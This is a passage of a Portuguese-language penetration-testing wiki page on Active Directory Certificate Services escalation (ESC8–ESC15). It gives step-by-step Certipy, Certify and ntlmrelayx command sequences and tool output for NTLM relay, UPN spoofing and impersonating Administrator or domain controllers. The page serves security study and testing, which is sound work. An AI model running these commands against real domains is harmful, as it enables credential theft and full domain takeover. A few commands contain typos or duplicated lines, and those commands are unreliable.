   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. O certificado resultante agora contém o OID malicioso de política de emissão e pode ser usado em ataques subsequentes (por exemplo, ESC13, escalada de domínio etc.).

> NOTA: O mesmo ataque pode ser executado com o Certipy ≥ 4.7 usando o comando `ca` e o parâmetro `-set-extension`.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>Relay de NTLM para endpoints HTTP do AD CS – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Explicação

> [!TIP]
> Em ambientes onde o **AD CS está instalado**, se existir um **endpoint de inscrição Web vulnerável** e pelo menos um **modelo de certificado estiver publicado** que permita **a inscrição de computadores do domínio e a autenticação de cliente** (como o modelo padrão **`Machine`** ), torna-se possível que **qualquer computador com o serviço de spooler ativo seja comprometido por um atacante**!

O AD CS é compatível com vários **métodos de inscrição baseados em HTTP** , disponibilizados por meio de funções adicionais de servidor que os administradores podem instalar. Essas interfaces de inscrição de certificados baseada em HTTP são suscetíveis a **ataques de retransmissão NTLM**. Um invasor, a partir de uma **máquina comprometida, pode se passar por qualquer conta do AD que se autentique por NTLM de entrada**. Ao se passar pela conta da vítima, um invasor pode acessar essas interfaces Web para **solicitar um certificado de autenticação de cliente usando os modelos de certificado `User` ou `Machine`**.

- A **interface de inscrição na Web** (um aplicativo ASP antigo disponível em `http://<caserver>/certsrv/`), usa HTTP por padrão, o que não oferece proteção contra ataques de retransmissão NTLM. Além disso, ela permite explicitamente apenas a autenticação NTLM por meio do cabeçalho HTTP Authorization, tornando inaplicáveis métodos de autenticação mais seguros, como o Kerberos.
- O **Serviço de Inscrição de Certificados** (CES), o **Serviço Web de Política de Inscrição de Certificados** (CEP) e o **Serviço de Inscrição de Dispositivos de Rede** (NDES) são compatíveis, por padrão, com a autenticação Negotiate por meio do cabeçalho HTTP Authorization. A autenticação Negotiate **é compatível com** Kerberos e **NTLM**, permitindo que um invasor **rebaixe para** a autenticação NTLM durante ataques de retransmissão. Embora esses serviços Web habilitem HTTPS por padrão, o HTTPS, por si só, **não protege contra ataques de retransmissão NTLM**. A proteção contra ataques de retransmissão NTLM em serviços HTTPS só é possível quando o HTTPS é combinado com a vinculação de canal. Infelizmente, o AD CS não ativa a Proteção Estendida para Autenticação no IIS, necessária para a vinculação de canal.<sup>[[6]](#references)</sup>

Um **problema** comum dos ataques de retransmissão NTLM é a **curta duração das sessões NTLM** e a incapacidade do invasor de interagir com serviços que **exigem assinatura NTLM**.

No entanto, essa limitação é superada ao explorar um ataque de retransmissão NTLM para obter um certificado para o usuário, pois o período de validade do certificado determina a duração da sessão, e o certificado pode ser usado com serviços que **exigem assinatura NTLM**. Para obter instruções sobre como usar um certificado roubado, consulte:


{{#ref}}
account-persistence.md
{{#endref}}

Outra limitação dos ataques de retransmissão NTLM é que **uma conta de vítima precisa se autenticar em uma máquina controlada pelo invasor**. O invasor pode esperar ou tentar **forçar** essa autenticação:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Exploração**

[**Certify**](https://github.com/GhostPack/Certify)’s `cas` enumera **pontos de extremidade HTTP do AD CS habilitados**:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

A propriedade `msPKI-Enrollment-Servers` é usada pelas Autoridades de Certificação (CAs) corporativas para armazenar pontos de extremidade do Serviço de Inscrição de Certificados (CES). É possível analisar e listar esses pontos de extremidade usando a ferramenta **Certutil.exe**:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Exploração com Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Exploração com [Certipy](https://github.com/ly4k/Certipy)

Por padrão, o Certipy faz a solicitação de certificado com base no modelo `Machine` ou `User`, determinado pelo fato de o nome da conta retransmitida terminar ou não em `$`. É possível especificar outro modelo usando o parâmetro `-template`.

Uma técnica como [PetitPotam](https://github.com/ly4k/PetitPotam) pode então ser usada para coagir a autenticação. Ao lidar com controladores de domínio, é necessário especificar `-template DomainController`.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Sem extensão de segurança - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Explicação

O valor **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) de **`msPKI-Enrollment-Flag`**, denominado ESC9, omite a extensão SID `szOID_NTDS_CA_SECURITY_EXT` de um certificado. Exemplos mais antigos de ESC9 dependem do comportamento de compatibilidade do KDC (`StrongCertificateBindingEnforcement=1`) ou de uma rota separada de mapeamento fraco do Schannel. O valor `1` é uma **configuração histórica de compatibilidade**, não um padrão atual: a Microsoft afirma que a substituição do KDC deixou de ter suporte com a atualização de segurança do Windows de 9 de setembro de 2025. Verifique as atualizações instaladas no destino e o endpoint de autenticação real antes de aplicar uma receita antiga.<sup>[[7]](#references)</sup> Consulte [orientações de implementação da Microsoft](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

As condições em que a configuração desse sinalizador se torna relevante incluem:

- Em um KDC antigo e compatível, a política efetiva de vinculação de certificados permite o mapeamento; alternativamente, o endpoint do Schannel habilita separadamente o mapeamento de UPN por meio do bit `0x4` de `CertificateMappingMethods`.
- O certificado está marcado com o sinalizador `CT_FLAG_NO_SECURITY_EXTENSION` na configuração `msPKI-Enrollment-Flag`.
- O certificado especifica qualquer EKU de autenticação de cliente.
- Há permissões `GenericWrite` sobre qualquer conta para comprometer outra.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Cenário de abuso

Suponha que `John@corp.local` tenha permissões `GenericWrite` sobre `Jane@corp.local`, com o objetivo de comprometer `Administrator@corp.local`. O modelo de certificado `ESC9`, no qual `Jane@corp.local` tem permissão para se inscrever, está configurado com o sinalizador `CT_FLAG_NO_SECURITY_EXTENSION` na configuração `msPKI-Enrollment-Flag`.

Primeiro, obtém-se o hash de `Jane` usando Shadow Credentials, graças à permissão `GenericWrite` de `John`:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Em seguida, o `userPrincipalName` de `Jane` é alterado para `Administrator`, omitindo intencionalmente a parte do domínio `@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Essa modificação não viola as restrições, visto que `Administrator@corp.local` continua distinto do `userPrincipalName` de `Administrator`.

Em seguida, solicita-se, como `Jane`, o modelo de certificado `ESC9`, marcado como vulnerável:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Observa-se que o `userPrincipalName` do certificado indica `Administrator`, sem nenhum “SID do objeto”.

O `userPrincipalName` de `Jane` é então restaurado ao valor original, `Jane@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

A tentativa de autenticação com o certificado emitido agora retorna o hash NT de `Administrator@corp.local`. O comando precisa incluir `-domain <domain>` devido à ausência de especificação de domínio no certificado:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Mapeamentos fracos de certificados - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Explicação

Duas políticas distintas de mapeamento de certificados são frequentemente abordadas no contexto de ESC10. Verifique a configuração no endpoint que realmente trata a autenticação relevante:

- `CertificateMappingMethods` do Schannel em `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` controla o mapeamento de certificados de cliente TLS no servidor da aplicação. O bit de UPN é `0x4`; o padrão é `0x18` (`0x8 | 0x10`) em sistemas atualizados.
- O KDC `StrongCertificateBindingEnforcement` em `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` historicamente controlava a compatibilidade de vinculação de certificados Kerberos. O valor `1` não é um padrão atual confiável, e a Microsoft encerrou o suporte a essa substituição com a atualização de segurança do Windows de 9 de setembro de 2025. Seu estado não descreve, por si só, o mapeamento UPN do Schannel.<sup>[[7]](#references)</sup>

**Caso 1**

Historicamente, quando um KDC mais antigo respeitava `StrongCertificateBindingEnforcement=0`; verifique o nível de atualização, pois a substituição não tem mais suporte em sistemas atuais com patches.

**Caso 2**

Quando o endpoint de certificado de cliente do Schannel tem o bit UPN (`0x4`) de `CertificateMappingMethods` habilitado. Essa é uma configuração separada da imposição de vinculação forte do KDC e ainda exige um certificado de autenticação de cliente que possa ser inscrito, além do controle efetivo do atributo da conta mapeada.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Caso de abuso 1

Em uma implantação mais antiga na qual o KDC ainda respeita `StrongCertificateBindingEnforcement=0`, o controle do `userPrincipalName` de uma conta pode fazer parte de um caminho de mapeamento fraco para outra conta. A inscrição do certificado, o mapeamento, a identidade de destino e a autenticação bem-sucedida necessários devem ser verificados separadamente; uma ACE `GenericWrite` ou um valor do registro, por si só, não comprova uma tomada de controle.

Por exemplo, tendo permissões `GenericWrite` sobre `Jane@corp.local`, um invasor tenta comprometer `Administrator@corp.local`. O procedimento é semelhante ao ESC9, permitindo a utilização de qualquer modelo de certificado.

Primeiro, o hash de `Jane` é obtido usando Shadow Credentials, explorando `GenericWrite`.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Em seguida, o `userPrincipalName` de `Jane` é alterado para `Administrator`, omitindo deliberadamente a parte `@corp.local` para evitar uma violação de restrição.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Depois disso, solicita-se um certificado que permita a autenticação de cliente como `Jane`, usando o modelo padrão `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

O `userPrincipalName` de `Jane` é então restaurado ao valor original, `Jane@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

A autenticação com o certificado obtido fornecerá o hash NT de `Administrator@corp.local`; é necessário especificar o domínio no comando, pois o certificado não contém detalhes do domínio.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Caso de abuso 2

Com o bit de sinalização `UPN` (`0x4`) incluído em `CertificateMappingMethods`, uma conta A com permissões `GenericWrite` pode comprometer qualquer conta B sem a propriedade `userPrincipalName`, incluindo contas de máquina e o administrador de domínio interno `Administrator`.

Neste caso, o objetivo é comprometer `DC$@corp.local`, começando pela obtenção do hash de `Jane` por meio de Shadow Credentials, aproveitando `GenericWrite`.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

O `userPrincipalName` de `Jane` é então definido como `DC$@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Um certificado para autenticação de cliente é solicitado como `Jane`, usando o modelo padrão `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

O `userPrincipalName` de `Jane` é restaurado ao valor original após esse processo.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Para autenticar por meio do Schannel, utiliza-se a opção `-ldap-shell` do Certipy, indicando que a autenticação foi bem-sucedida como `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Por meio do shell LDAP, comandos como `set_rbcd` permitem ataques de delegação restrita baseada em recursos (RBCD), podendo comprometer o controlador de domínio.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Esta vulnerabilidade também se estende a qualquer conta de usuário sem um `userPrincipalName` ou cujo valor não corresponda ao `sAMAccountName`. A conta padrão `Administrator@corp.local` é um alvo prioritário devido aos seus privilégios elevados no LDAP e à ausência de um `userPrincipalName` por padrão.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>Encaminhamento de NTLM para ICPR — ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Explicação

Se o servidor da CA não estiver configurado com `IF_ENFORCEENCRYPTICERTREQUEST`, será possível realizar ataques de retransmissão NTLM sem assinatura por meio do serviço RPC. [Referência aqui](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

Você pode usar `certipy` para verificar se `Enforce Encryption for Requests` está desativado; o certipy exibirá as vulnerabilidades `ESC11`.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Cenário de exploração

É necessário configurar um servidor de retransmissão:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Observação: para controladores de domínio, é necessário especificar `-template` em DomainController.

Ou use o [fork do impacket de sploutchy](https://github.com/sploutchy/impacket):

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Acesso ao shell da CA do ADCS com YubiHSM — ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Explicação

Os administradores podem configurar a Autoridade de Certificação para armazenar a chave em um dispositivo externo, como o “Yubico YubiHSM2”.

Se um dispositivo USB estiver conectado ao servidor da CA por uma porta USB, ou a um servidor de dispositivos USB caso o servidor da CA seja uma máquina virtual, será necessária uma chave de autenticação (às vezes chamada de “senha”) para que o Provedor de Armazenamento de Chaves gere e utilize chaves no YubiHSM.

Essa chave/senha é armazenada em texto sem formatação no Registro, em `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword`.

Referência [aqui](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Cenário de exploração

Se a chave privada da CA estiver armazenada em um dispositivo USB físico, será possível recuperá-la ao obter acesso ao shell.

Primeiro, é necessário obter o certificado da CA (que é público) e, em seguida:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Por fim, use o comando certutil `-sign` para forjar um novo certificado arbitrário usando o certificado da CA e sua chave privada.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Abuso de vínculo de grupo OID — ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Explicação

O atributo `msPKI-Certificate-Policy` permite adicionar a política de emissão ao modelo de certificado. Os objetos `msPKI-Enterprise-Oid`, responsáveis pelas políticas de emissão, podem ser encontrados no Contexto de Nomeação de Configuração (CN=OID,CN=Public Key Services,CN=Services) do contêiner OID da PKI. Uma política pode ser vinculada a um grupo do AD usando o atributo `msDS-OIDToGroupLink` desse objeto, permitindo que um sistema autorize um usuário que apresente o certificado como se fosse membro do grupo. [Referência aqui](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Em outras palavras, quando um usuário tem permissão para inscrever-se em um certificado e o certificado está vinculado a um grupo OID, o usuário pode herdar os privilégios desse grupo.

Use [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) para encontrar OIDToGroupLink:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Cenário de abuso

Para encontrar uma permissão de usuário que possa ser usada, execute `certipy find` ou `Certify.exe find /showAllPermissions`.

Se `John` tiver permissão para se inscrever em `VulnerableTemplate`, o usuário poderá herdar os privilégios do grupo `VulnerableGroup`.

Tudo o que precisa fazer é especificar o modelo; ele obterá um certificado com os direitos de OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Abuso de mapeamento explícito de certificados — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Explicação

A descrição em https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping é extraordinariamente completa. Abaixo está uma citação do texto original.<sup>[[14]](#references)</sup>

ESC14 aborda vulnerabilidades decorrentes de "mapeamento explícito fraco de certificados", principalmente por meio do uso indevido ou da configuração insegura do atributo `altSecurityIdentities` em contas de usuário ou computador do Active Directory. Esse atributo multivalorado permite que os administradores associem manualmente certificados X.509 a uma conta do AD para fins de autenticação. Quando preenchidos, esses mapeamentos explícitos podem substituir a lógica padrão de mapeamento de certificados, que normalmente se baseia em UPNs ou nomes DNS no SAN do certificado, ou no SID incorporado à extensão de segurança `szOID_NTDS_CA_SECURITY_EXT`.

O mapeamento é considerado "fraco" quando o valor de string usado no atributo `altSecurityIdentities` para identificar um certificado é amplo demais, fácil de adivinhar, depende de campos de certificado não exclusivos ou usa componentes de certificado fáceis de falsificar. Se um invasor puder obter ou criar um certificado cujos atributos correspondam a esse mapeamento explícito fracamente definido para uma conta privilegiada, poderá usar esse certificado para se autenticar como essa conta e se passar por ela.

Exemplos de strings de mapeamento potencialmente fracas de `altSecurityIdentities` incluem:

- Mapeamento apenas pelo nome comum (CN) do assunto: por exemplo, `X509:<S>CN=SomeUser`. Um invasor pode conseguir obter um certificado com esse CN de uma fonte menos segura.
- Uso de nomes distintos do emissor (DNs) ou DNs do assunto excessivamente genéricos, sem qualificadores adicionais, como um número de série específico ou um identificador de chave do assunto: por exemplo, `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Uso de outros padrões previsíveis ou identificadores não criptográficos que um invasor talvez consiga satisfazer em um certificado que possa obter legitimamente ou forjar (se tiver comprometido uma CA ou encontrado um modelo vulnerável, como no ESC1).

O atributo `altSecurityIdentities` oferece suporte a vários formatos de mapeamento, como:

- `X509:<I>IssuerDN<S>SubjectDN` (mapeia pelo DN completo do emissor e do assunto)
- `X509:<SKI>SubjectKeyIdentifier` (mapeia pelo valor da extensão Subject Key Identifier do certificado)
- `X509:<SR>SerialNumberBackedByIssuerDN` (mapeia pelo número de série, qualificado implicitamente pelo DN do emissor) — esse não é um formato padrão; normalmente, usa-se `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (mapeia por um nome RFC822, normalmente um endereço de e-mail, do SAN)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (mapeia por um hash SHA1 da chave pública bruta do certificado — geralmente forte)

A segurança desses mapeamentos depende dos identificadores usados no mapeamento. A Microsoft classifica como **fracos** os mapeamentos baseados em nomes de email ou de entidade, incluindo `X509:<RFC822>`. No modo de imposição total, um certificado sem um mapeamento forte é rejeitado; a atualização de segurança do Windows de setembro de 2025 removeu a opção de voltar ao modo de compatibilidade. Portanto, um mapeamento fraco, por si só, não é um caminho confiável para personificação atualmente. Verifique o nível real de aplicação de atualizações do controlador de domínio e o comportamento do mapeamento de certificados antes de avaliar um cenário de mapeamento fraco. O acesso de gravação a `altSecurityIdentities` é uma pista distinta: um invasor com um certificado confiável adequado pode conseguir adicionar um mapeamento explícito **forte** , sujeito às permissões efetivas e à validação do certificado. Consulte [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) e [a pesquisa sobre ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

As falhas de autenticação por certificado também precisam ser diagnosticadas: uma conta de destino desativada ou uma senha expirada pode impedir o login mesmo quando o certificado permanece válido.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Cenário de abuso

O ESC14 tem como alvo **mapeamentos explícitos de certificados** no Active Directory (AD), especificamente o atributo `altSecurityIdentities`. Se esse atributo estiver definido (por projeto ou configuração incorreta), os invasores poderão personificar contas apresentando certificados que correspondam ao mapeamento.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Cenário A: o invasor pode gravar em `altSecurityIdentities`

 **Pré-condição**: o invasor tem permissões de gravação no atributo `altSecurityIdentities` da conta de destino ou permissão para concedê-las na forma de uma das seguintes permissões no objeto AD de destino:  
- Gravar propriedade `altSecurityIdentities`  
- Gravar propriedade `Public-Information`  
- Gravar propriedade (todas)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Proprietário*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Cenário B: o destino tem um mapeamento fraco por X509RFC822 (email)

- **Pré-condição histórica/condicional**: o destino tem um mapeamento X509RFC822 fraco em `altSecurityIdentities`, o invasor pode editar o atributo `mail` de um requerente de inscrição, e um modelo adequado inclui esse email em um certificado de autenticação de cliente sem uma associação SID conflitante. A autenticação também exige um ambiente que ainda aceite o mapeamento fraco; a imposição total rejeita mapeamentos de certificados exclusivamente fracos. Um atributo `mail` gravável, por si só, é apenas uma pista.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Cenário C: o destino tem um mapeamento X509IssuerSubject

- **Pré-condição**: o destino tem um mapeamento explícito X509IssuerSubject fraco em `altSecurityIdentities`. O invasor pode definir o atributo `cn` ou `dNSHostName` em uma entidade principal vítima para corresponder ao assunto do mapeamento X509IssuerSubject do destino. Em seguida, o invasor pode inscrever um certificado como a vítima e usá-lo para se autenticar como o destino.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Cenário D: o destino tem um mapeamento X509SubjectOnly

- **Pré-requisito**: O alvo tem um mapeamento explícito fraco X509SubjectOnly em `altSecurityIdentities`. O atacante pode definir o atributo `cn` ou `dNSHostName` de uma entidade principal vítima para corresponder ao assunto do mapeamento X509SubjectOnly do alvo. Em seguida, o atacante pode inscrever um certificado como a vítima e usá-lo para se autenticar como o alvo.
### <span class="translation-source-anchor" id="concrete-operations"></span>operações concretas
#### <span class="translation-source-anchor" id="scenario-a"></span>Cenário A

Solicitar um certificado do modelo de certificado `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Salvar e converter o certificado

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Autenticar (usando o certificado)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Limpeza (opcional)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Para conhecer métodos de ataque mais específicos em diversos cenários, consulte: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>Políticas de Aplicativo EKUwu (CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Explicação

A [pesquisa original sobre ESC15](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) explica como as políticas de aplicativo fornecidas em uma solicitação para um modelo V1 podem substituir o Uso Estendido de Chave configurado em uma **CA emissora sem correção**.<sup>[[15]](#references)</sup> Um candidato também precisa de um modelo publicado, disponível para inscrição, que permita as propriedades de assunto/solicitação necessárias e não tenha aprovação bloqueadora nem requisito de assinatura. Os direitos de inscrição, por si só, não comprovam a exploração. O uso do Certificate Request Agent pode depender adicionalmente de um segundo modelo adequado e de restrições de agente de inscrição; confirme o estado das correções da CA e o resultado da emissão antes de alegar que esse caminho é viável.

### <span class="translation-source-anchor" id="abuse-7"></span>Abuso

A [documentação do Certipy sobre escalonamento de privilégios](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) contém exemplos de uso mais detalhados.<sup>[[14]](#references)</sup>


O comando `find` do Certipy pode ajudar a identificar modelos V1 potencialmente vulneráveis ao ESC15 caso a CA não tenha sido corrigida.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Cenário A: Impersonação direta via Schannel

**Etapa 1: Solicitar um certificado, injetando a política de aplicativo "Autenticação de Cliente" e o UPN do alvo.** O atacante `attacker@corp.local` tem como alvo `administrator@corp.local` usando o modelo V1 "WebServer" (que permite que o solicitante forneça o assunto).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: O modelo V1 vulnerável com a opção "O solicitante fornece o assunto".
- `-application-policies 'Client Authentication'`: Injeta o OID `1.3.6.1.5.5.7.3.2` na extensão Application Policies da CSR.
- `-upn 'administrator@corp.local'`: Define o UPN no SAN para a impersonação.

**Etapa 2: Autenticar via Schannel (LDAPS) usando o certificado obtido.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Cenário B: Impersonação por PKINIT/Kerberos via abuso de agente de inscrição

**Etapa 1: Solicite um certificado de um modelo V1 (com "Enrollee supplies subject"), injetando a política de aplicação "Certificate Request Agent".** Este certificado é para o invasor (`attacker@corp.local`) se tornar um agente de inscrição. Nenhum UPN é especificado para a identidade do próprio invasor aqui, pois o objetivo é obter a capacidade de agente.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

